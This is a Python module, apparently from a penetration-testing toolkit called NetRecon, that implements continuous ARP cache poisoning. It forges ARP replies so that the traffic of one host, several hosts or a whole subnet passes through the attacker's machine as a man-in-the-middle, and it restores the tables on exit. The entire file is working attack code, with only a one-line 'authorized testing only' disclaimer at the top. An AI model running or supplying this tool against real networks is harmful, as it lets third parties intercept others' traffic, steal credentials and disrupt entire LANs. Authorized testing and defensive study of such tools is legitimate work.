"""
NetRecon — ARP Spoofer Module
Positions the attacker between victim(s) and gateway via continuous
ARP cache poisoning. Supports single-target, multi-target, and
subnet-wide poisoning with auto-restore on exit.

⚠️  Authorized testing only. ARP spoofing is illegal on unauthorized networks.
"""

from __future__ import annotations

import atexit
import ipaddress
import signal
import threading
import time
from typing import Callable, Optional

from netrecon.utils.console import console, print_info, print_success, print_warning


# ── helpers ───────────────────────────────────────────────────────────────────

def _resolve_mac(ip: str) -> Optional[str]:
    """Resolve an IP → MAC via ARP (kernel table then Scapy probe)."""
    import subprocess
    try:
        r = subprocess.run(["arp", "-n", ip], capture_output=True, text=True, timeout=3)
        for line in r.stdout.splitlines():
            parts = line.split()
            if len(parts) >= 3 and ":" in parts[2] and len(parts[2]) == 17:
                return parts[2].upper()
    except Exception:
        pass
    try:
        from scapy.all import ARP, Ether, srp
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        answered, _ = srp(pkt, timeout=2, verbose=False)
        if answered:
            return answered[0][1].hwsrc.upper()
    except Exception:
        pass
    return None


def _send_arp(pdst: str, hwdst: str, psrc: str, hwsrc: str = None,
              op: int = 2, count: int = 1) -> None:
    """Send ARP packet(s) using Scapy."""
    from scapy.all import ARP, send
    kwargs = dict(op=op, pdst=pdst, hwdst=hwdst, psrc=psrc)
    if hwsrc:
        kwargs["hwsrc"] = hwsrc
    send(ARP(**kwargs), verbose=False, count=count)


# ── ARPTarget dataclass ───────────────────────────────────────────────────────

class ARPTarget:
    """Holds resolved IPs/MACs for one victim↔gateway pair."""
    def __init__(self, victim_ip: str, gateway_ip: str):
        self.victim_ip   = victim_ip
        self.gateway_ip  = gateway_ip
        self.victim_mac  = _resolve_mac(victim_ip)
        self.gateway_mac = _resolve_mac(gateway_ip)

    def is_resolved(self) -> bool:
        return bool(self.victim_mac and self.gateway_mac)

    def __repr__(self):
        return f"<ARPTarget {self.victim_ip} → {self.gateway_ip}>"


# ── Main ARPSpoofer ───────────────────────────────────────────────────────────

class ARPSpoofer:
    """Continuous bidirectional ARP cache poisoning engine.

    Poisons both victim→gateway and gateway→victim entries so all traffic
    flows through the attacker machine (IP forwarding must be enabled
    separately via ``netfilter.enable_ip_forward()``).

    Usage::

        spoofer = ARPSpoofer("eth0", interval=2)
        spoofer.add_target("192.168.1.5", "192.168.1.1")
        spoofer.start()
        # ... do attack work ...
        spoofer.stop()   # sends corrective ARP packets, restores tables
    """

    def __init__(
        self,
        interface: str,
        interval:  float = 2.0,
        on_tick:   Optional[Callable[[int], None]] = None,
    ):
        """
        Args:
            interface: Network interface (e.g. ``"eth0"``).
            interval:  Seconds between ARP poison rounds (default 2.0).
            on_tick:   Optional callback called every round with poison count.
        """
        self.interface = interface
        self.interval  = interval
        self.on_tick   = on_tick

        self._targets:  list[ARPTarget] = []
        self._running   = False
        self._thread:   Optional[threading.Thread] = None
        self._packets_sent = 0
        self._lock      = threading.Lock()

        atexit.register(self._cleanup)
        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                signal.signal(sig, self._signal_handler)
            except (OSError, ValueError):
                pass

    # ── Target management ─────────────────────────────────────────────────────

    def add_target(self, victim_ip: str, gateway_ip: str) -> ARPTarget:
        """Resolve and register a victim/gateway pair.

        Args:
            victim_ip:   IP of the host to MITM.
            gateway_ip:  IP of the gateway/router.

        Returns:
            ``ARPTarget`` with resolved MACs (or raises if unresolvable).

        Raises:
            RuntimeError: If victim or gateway MAC cannot be resolved.
        """
        t = ARPTarget(victim_ip, gateway_ip)
        if not t.victim_mac:
            raise RuntimeError(
                f"Cannot resolve MAC for victim {victim_ip}. "
                "Is the host online and reachable?"
            )
        if not t.gateway_mac:
            raise RuntimeError(
                f"Cannot resolve MAC for gateway {gateway_ip}. "
                "Check your default route."
            )
        with self._lock:
            self._targets.append(t)
        return t

    def add_subnet(self, gateway_ip: str, subnet_cidr: str) -> list[ARPTarget]:
        """Poison every host in a subnet (use responsibly — affects the whole LAN).

        Args:
            gateway_ip:  IP of the gateway.
            subnet_cidr: CIDR notation, e.g. ``"192.168.1.0/24"``.

        Returns:
            List of successfully resolved ``ARPTarget`` objects.
        """
        net = ipaddress.IPv4Network(subnet_cidr, strict=False)
        resolved = []
        for host in net.hosts():
            ip = str(host)
            if ip == gateway_ip:
                continue
            try:
                t = self.add_target(ip, gateway_ip)
                resolved.append(t)
            except RuntimeError:
                pass   # host offline / unreachable
        return resolved

    def get_targets(self) -> list[ARPTarget]:
        with self._lock:
            return list(self._targets)

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin background ARP poisoning loop."""
        if self._running:
            return
        self._running = True
        self._thread  = threading.Thread(target=self._loop, daemon=True,
                                          name="arp-spoofer")
        self._thread.start()

    def stop(self) -> None:
        """Stop poisoning and restore correct ARP tables."""
        self._running = False
        if self._thread:
            self._thread.join(timeout=max(self.interval * 2, 5))
        self._restore_all()

    @property
    def packets_sent(self) -> int:
        return self._packets_sent

    def is_running(self) -> bool:
        return self._running

    # ── Internal ──────────────────────────────────────────────────────────────

    def _loop(self) -> None:
        while self._running:
            with self._lock:
                targets = list(self._targets)
            for t in targets:
                try:
                    # Tell victim: "I am the gateway"
                    _send_arp(
                        pdst=t.victim_ip, hwdst=t.victim_mac,
                        psrc=t.gateway_ip
                    )
                    # Tell gateway: "I am the victim"
                    _send_arp(
                        pdst=t.gateway_ip, hwdst=t.gateway_mac,
                        psrc=t.victim_ip
                    )
                    self._packets_sent += 2
                except Exception:
                    pass
            if self.on_tick:
                try:
                    self.on_tick(self._packets_sent)
                except Exception:
                    pass
            time.sleep(self.interval)

    def _restore_all(self) -> None:
        """Send corrective ARP replies to all targets (×4 for reliability)."""
        with self._lock:
            targets = list(self._targets)
        for t in targets:
            try:
                # Correct victim's table
                _send_arp(
                    pdst=t.victim_ip, hwdst=t.victim_mac,
                    psrc=t.gateway_ip, hwsrc=t.gateway_mac,
                    count=4,
                )
                # Correct gateway's table
                _send_arp(
                    pdst=t.gateway_ip, hwdst=t.gateway_mac,
                    psrc=t.victim_ip, hwsrc=t.victim_mac,
                    count=4,
                )
            except Exception:
                pass

    def _cleanup(self) -> None:
        if self._running:
            self._running = False
            self._restore_all()

    def _signal_handler(self, signum, frame) -> None:
        self._cleanup()
        raise SystemExit(0)
